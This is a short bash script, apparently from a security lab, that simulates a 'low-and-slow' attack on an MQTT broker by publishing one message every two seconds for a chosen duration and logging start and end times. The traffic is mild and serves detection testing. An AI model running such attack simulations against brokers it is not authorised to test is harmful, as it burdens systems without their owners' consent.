#!/bin/bash
# Low-and-slow: one publish every 2 seconds for a long period.
# Usage: ./attack_low_slow.sh [duration_seconds]   (default 180)   -- lab use only
source "$(dirname "$0")/common.sh"

DURATION=${1:-180}

echo "[LOW_SLOW] start_time=$(date -Iseconds)"
END=$((SECONDS + DURATION))
while [ $SECONDS -lt $END ]; do
  mosquitto_pub -h "$BROKER" -t "slow/topic" -m "slow_attack_message" -i "slow_client" >/dev/null 2>&1
  sleep 2
done
echo "[LOW_SLOW] end_time=$(date -Iseconds)"
